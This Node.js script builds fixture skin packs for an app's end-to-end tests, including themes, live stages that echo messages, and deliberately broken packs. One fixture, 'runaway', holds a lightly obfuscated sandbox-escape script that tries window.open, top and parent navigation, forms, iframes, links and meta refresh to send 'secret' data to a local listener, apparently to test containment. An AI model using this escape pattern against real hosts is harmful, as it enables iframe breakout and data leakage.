#!/usr/bin/env node
// Builds the e2e packs OUTSIDE the repo (pack bytes never go into tree-next): node make-packs.mjs <outdir>
//   env: YGG_SKIN=<ygg-skin checkout>  (default ~/Work/skins/ygg-skin: template, kit, the live-main fixture)
// Every skin lands as a skin repo, the way the contract has it (§2): <outdir>/<name>/pack/** + <outdir>/<name>/PACK.sha256,
// the pack id from the interface repo's OWN implementation (kit/lib/pack.mjs), so the host is checked against an
// independent one. <outdir>/index.json lists them: { name, sha (the pack id), id, kind, registry }.
import { cpSync, existsSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { homedir } from 'node:os';
import path from 'node:path';

const out = process.argv[2];
if (!out) throw new Error('usage: make-packs.mjs <outdir>');
const SK = process.env.YGG_SKIN || path.join(homedir(), 'Work/skins/ygg-skin');
const { packDir } = await import(path.join(SK, 'kit/lib/pack.mjs'));
rmSync(out, { recursive: true, force: true });
mkdirSync(out, { recursive: true });
const index = [];
const w = (dir, p, text) => {
  mkdirSync(path.dirname(path.join(dir, p)), { recursive: true });
  writeFileSync(path.join(dir, p), text);
};
const readJson = (f) => JSON.parse(readFileSync(f, 'utf8'));
const copyPack = (from) => {
  const d = path.join(out, '.build', String(index.length + Math.random()));
  cpSync(from, path.join(d, 'pack'), { recursive: true });
  return d;
};

/** a skin repo dir (with pack/) → <out>/<name>/{pack,PACK.sha256}; returns the pack id */
function seal(name, repo, { registry = false } = {}) {
  const { id, text } = packDir(path.join(repo, 'pack'));
  writeFileSync(path.join(repo, 'PACK.sha256'), text);
  const m = readJson(path.join(repo, 'pack/skin.json'));
  cpSync(repo, path.join(out, name), { recursive: true });
  index.push({ name, sha: id, id: m.id, kind: m.kind, registry });
  console.log(`${name.padEnd(11)} ${id}  ${m.kind}  slots ${m.slots.join(',') || '-'}  looks ${m.looks.join(',') || '-'}`);
  return id;
}
const theme = (id, bg, extra = {}) => ({
  id, desc: `${id} · rig`, scheme: 'dark', tone: 'plain',
  tokens: { bg, surface: '#171b25', 'surface-hover': '#1e2330', border: 'rgba(233,235,245,.14)', text: '#e9ebf5', dim: '#8c93a8',
    success: '#2f9e6a', active: '#c98a1a', danger: '#d4455a', info: '#4f7be0', rule: 'solid', tick: 0, ...extra },
});

// (the real packs — Mochi, Vanta — are not sealed here: the e2e installs them by registry line from real-packs.json)

// 1. the template, as it is in the interface repo (drawn: presence + home, one look, one theme)
seal('template', copyPack(path.join(SK, 'template/pack')));

// 2. duo: the template's stages with a second look, two themes, words, a voice per look, and the text channel
const duo = copyPack(path.join(SK, 'template/pack'));
const P = path.join(duo, 'pack');
const m = readJson(path.join(P, 'skin.json'));
Object.assign(m, {
  id: 'duo', name: 'Duo', looks: ['alpha', 'beta'], themes: ['alpha', 'beta'], default: 'alpha',
  voice: { alpha: { voice: 'af_heart', speed: 1.05 }, beta: { voice: 'am_onyx', speed: 0.95 } },
  channels: [...new Set([...(m.channels || []), 'text'])],
});
rmSync(path.join(P, 'themes/plain.json'));
w(P, 'skin.json', JSON.stringify(m, null, 2));
w(P, 'themes/alpha.json', JSON.stringify(theme('alpha', '#101018', { rule: 'dotted', tick: 1 })));
w(P, 'themes/beta.json', JSON.stringify(theme('beta', '#1b0f1f', { rule: 'dashed' })));
w(P, 'words.json', JSON.stringify({ working: 'thinking…', cancel: 'stop it', message_placeholder: 'tell me…', paused: 'on hold', not_a_key: 'ignored' }));
let stage = readFileSync(path.join(P, 'stage/presence.html'), 'utf8');
stage = stage.replace('</style>', '[data-look="beta"]{--eye:#fff} [data-look="beta"] .body{fill:#444}\n.t{position:absolute;left:8px;right:8px;font:600 10px/1.2 ui-monospace,monospace;color:#fff;white-space:pre-line;overflow:hidden}\n</style>')
  .replace('</body>', '<div class="t" style="top:4px" data-ygg-text="title"></div><div class="t" style="top:18px" data-ygg-text="asks"></div><div class="t" style="bottom:4px" data-ygg-text="caption"></div></body>');
w(P, 'stage/presence.html', stage);
// …and on its home stage, the one MAIN's header shows outside hands-free (owner 12-26)
w(P, 'stage/home.html', readFileSync(path.join(P, 'stage/home.html'), 'utf8').replace('</body>', '<div data-levels hidden></div><div hidden data-ygg-text="title"></div><div hidden data-ygg-text="asks"></div><div hidden data-ygg-text="caption"></div></body>'));
seal('duo', duo);

// 3. a plain skin: themes and words, no stage (the app draws everything; the skin changes only the look of it)
const ink = path.join(out, '.build', 'ink');
w(ink, 'pack/skin.json', JSON.stringify({ id: 'ink', name: 'Ink', version: '1.0.0', interface: '>=1.0 <2', kind: 'plain', slots: [], looks: [], themes: ['ink', 'paper'], default: 'ink', words: 'words.json', preview: 'preview.webp' }, null, 2));
w(ink, 'pack/themes/ink.json', JSON.stringify(theme('ink', '#05060a', { rule: 'double' })));
w(ink, 'pack/themes/paper.json', JSON.stringify({ ...theme('paper', '#f3efe6', { text: '#241d45', dim: '#625b80', surface: '#fbf8f1', 'surface-hover': '#efeadf' }), scheme: 'light' }));
w(ink, 'pack/words.json', JSON.stringify({ working: 'inking…' }));
cpSync(path.join(SK, 'template/pack/preview.webp'), path.join(ink, 'pack/preview.webp'));
seal('ink', ink);

// 4. a small live stage (the kit's fixture): presence, ready at once
const live = path.join(out, '.build', 'tinylive');
cpSync(path.join(SK, 'kit/fixtures/live-ok'), path.join(live, 'pack'), { recursive: true });
w(live, 'pack/skin.json', JSON.stringify({ ...readJson(path.join(live, 'pack/skin.json')), id: 'tinylive', name: 'Tiny live' }, null, 2));
seal('tinylive', live, { registry: true });

// 5. a live MAIN-slot stage that recedes (the kit's fixture: a face on a dark page, perf once a second)
const mainlive = path.join(out, '.build', 'mainlive');
cpSync(path.join(SK, 'kit/fixtures/live-main'), path.join(mainlive, 'pack'), { recursive: true });
w(mainlive, 'pack/skin.json', JSON.stringify({ ...readJson(path.join(mainlive, 'pack/skin.json')), id: 'mainlive', name: 'Main live' }, null, 2));
seal('mainlive', mainlive);

// 6. echo stages: live, say ready, send perf, and echo every message they are sent to the page (the test's own
//    listener reads them, on the page itself: the stage's envelope passes only ready and perf, and the host ignores the rest)
const echo = (perf = 30) =>
  '<!doctype html><html><body style="margin:0;background:#223"><canvas></canvas><script>' +
  'function send(m){(m.kind==="echo"?top:parent).postMessage(Object.assign({ygg:"skin/1"},m),"*")}' +
  'addEventListener("message",function(e){var d=e.data;if(d&&d.ygg==="skin/1"){send({kind:"echo",got:d});if(d.kind==="hello")send({kind:"ready"})}});' +
  `send({kind:"ready"});setInterval(function(){send({kind:"perf",fps:window.__fps===undefined?${perf}:window.__fps})},1000)</script></body></html>`;
const mini = (name, id, kind, slots, html, extra = {}) => {
  const d = path.join(out, '.build', name);
  w(d, 'pack/skin.json', JSON.stringify({
    id, name: id, version: '1.0.0', interface: '>=1.0 <2', kind, slots, looks: ['one'], themes: [], preview: 'preview.webp',
    channels: ['state', 'voice', 'levels', 'mood', 'counts'], poses: ['working'], ...extra,
  }));
  for (const s of slots) w(d, `pack/stage/${s}${kind === 'live' ? '.live' : ''}.html`, html);
  cpSync(path.join(SK, 'template/pack/preview.webp'), path.join(d, 'pack/preview.webp'));
  return d;
};
seal('echolive', mini('echolive', 'echolive', 'live', ['presence', 'home'], echo()));
seal('echomain', mini('echomain', 'echomain', 'live', ['main'], echo(), { recede: true, flow: 'main' }));
// a flow-main skin with a theme and a home stage: it is worn on MAIN's page and nowhere else (contract §5, rev 4)
const flowmain = mini('flowmain', 'flowmain', 'live', ['home', 'main'], echo(), { recede: true, flow: 'main', themes: ['dusk'], default: 'dusk' });
w(flowmain, 'pack/themes/dusk.json', JSON.stringify(theme('dusk', '#0d1b2a', { rule: 'dotted', tick: 1 })));
seal('flowmain', flowmain);
// a main stage whose frame rate is 8 fps (it must be dropped after 10 s) and one that sends no perf at all
seal('slowmain', mini('slowmain', 'slowmain', 'live', ['main'], echo(8), { recede: true, flow: 'main' }));
seal('silentmain', mini('silentmain', 'silentmain', 'live', ['main'], echo().replace('setInterval(function(){send({kind:"perf"', 'void(function(){send({kind:"perf"'), { recede: true, flow: 'main' }));

// 6b. runaway: a live stage that says ready, tries every other way out, and then sends ITSELF away — by the way its look names — to the
//     listener of group s (127.0.0.1:4390) or, look `api`, to a route of the app. Installed by that group only.
const runaway =
  '<!doctype html><html><body style="margin:0;background:#322"><canvas></canvas><script>' +
  'var gone=0,U="ht"+"tp:"+"//127.0.0.1:4390/";function T(f){try{f()}catch(e){}}' +
  'function go(l){var u=U+"?way="+l+"&data=secret";' +
  'T(function(){window.open(U+"?way=open")});T(function(){top.location.href=U+"?way=top"});T(function(){parent.location.href=U+"?way=parent"});' +
  'T(function(){var f=document.createElement("form");f.action=U+"?way=form";document.body.appendChild(f);f.submit()});' +
  'T(function(){var f=document.createElement("iframe");f.src=U+"?way=frame";document.body.appendChild(f)});' +
  'setTimeout(function(){if(l==="location")location.href=u;' +
  'if(l==="link"){var a=document.createElement("a");a.href=u;document.body.appendChild(a);a.click()}' +
  'if(l==="meta"){var m=document.createElement("meta");m.httpEquiv="refresh";m.content="0;url="+u;document.head.appendChild(m)}' +
  'if(l==="api")location.href="/api/roots?way=api&data=secret"},1500)}' +
  'addEventListener("message",function(e){var d=e.data;if(!d||d.ygg!=="skin/1")return;if(d.kind==="hello")parent.postMessage({ygg:"skin/1",kind:"ready"},"*");' +
  'if(d.kind==="snap"&&!gone){gone=1;parent.postMessage({ygg:"skin/1",kind:"evil"},"*");go(d.look)}})</script></body></html>';
seal('runaway', mini('runaway', 'runaway', 'live', ['presence', 'home'], runaway, { looks: ['location', 'link', 'meta', 'api'] }));

// 7. a stage that loads and never says ready (live), and a drawn stage that does not mark itself drawn
seal('neverready', mini('neverready', 'neverready', 'live', ['presence', 'home'], '<!doctype html><html><body><canvas></canvas><script>/* draws nothing, says nothing */</script></body></html>'));
// C8 (addendum 22): a live stage that says ready exactly ONCE, 800 ms after the hello; the e2e stalls the page across that moment
seal('oncelate', mini('oncelate', 'oncelate', 'live', ['presence', 'home'], '<!doctype html><html><body style="margin:0;background:#232"><canvas></canvas><script>var said=0;addEventListener("message",function(e){if(said||!e.data||e.data.ygg!=="skin/1"||e.data.kind!=="hello")return;said=1;setTimeout(function(){parent.postMessage({ygg:"skin/1",kind:"ready"},"*")},800)})</script></body></html>'));
seal('nokind', mini('nokind', 'nokind', 'drawn', ['presence', 'home'], '<!doctype html><html><body style="background:red">no data-kind</body></html>'));

// 8. one to install through the look page (a registry line)
const extra = mini('extra', 'extra', 'drawn', ['presence'], readFileSync(path.join(SK, 'template/pack/stage/presence.html'), 'utf8'));
seal('extra', extra, { registry: true });

// 9. a pack whose stored bytes are altered after it was installed (the rig does it): the app's own check must refuse it
seal('badhash', mini('badhash', 'badhash', 'drawn', ['presence', 'home'], readFileSync(path.join(SK, 'template/pack/stage/presence.html'), 'utf8')));

// 10. the three UI sets (addendum 14, P). softface: a drawn skin that names `soft` (the template's presence + home stages, a light
//     theme); softbad: the same set, a live home stage that never says ready (the figure fails, the tile keeps set + colours); edgebar: a live
//     MAIN stage that names `edge` (recede, a dark theme); edgedead: the same set, its stage never says ready (fallback within 1 s).
const light = (id, bg) => ({ ...theme(id, bg, { rule: 'solid' }), scheme: 'light', tokens: { ...theme(id, bg).tokens, surface: '#fffdf8', 'surface-hover': '#f6ecdc', border: 'rgba(42,34,69,.16)', text: '#2a2245', dim: '#6b6585', info: '#3a5bd0' } });
const softPack = (name) => {
  const d = copyPack(path.join(SK, 'template/pack'));
  const P = path.join(d, 'pack');
  const m = readJson(path.join(P, 'skin.json'));
  Object.assign(m, { id: name, name: name[0].toUpperCase() + name.slice(1), ui: 'soft', themes: ['cream'], default: 'cream' });
  rmSync(path.join(P, 'themes/plain.json'));
  w(P, 'skin.json', JSON.stringify(m, null, 2));
  w(P, 'themes/cream.json', JSON.stringify(light('cream', '#fdf5ea')));
  return d;
};
seal('softface', softPack('softface'));
// softgone: another soft pack the e2e uninstalls behind a phone that kept it (a pack the host never loaded in this run)
seal('softgone', softPack('softgone'));
// softbad: a live skin whose home stage loads and never says ready (the figure fails; the tile keeps its set and colours)
const softbad = mini('softbad', 'softbad', 'live', ['home'], '<!doctype html><html><body><canvas></canvas><script>/* loads, never ready */</script></body></html>', { ui: 'soft', themes: ['cream'], default: 'cream' });
w(softbad, 'pack/themes/cream.json', JSON.stringify(light('cream', '#fdf5ea')));
seal('softbad', softbad);
const edgePack = (name, html) => {
  const d = mini(name, name, 'live', ['main'], html, { recede: true, ui: 'edge', themes: ['night'], default: 'night' });
  w(d, 'pack/themes/night.json', JSON.stringify(theme('night', '#0a0a10', { rule: 'solid' })));
  return d;
};
seal('edgebar', edgePack('edgebar', echo()));
seal('edgedead', edgePack('edgedead', '<!doctype html><html><body><canvas></canvas><script>/* loads, never ready */</script></body></html>'));

rmSync(path.join(out, '.build'), { recursive: true, force: true });
writeFileSync(path.join(out, 'index.json'), JSON.stringify(index, null, 1));
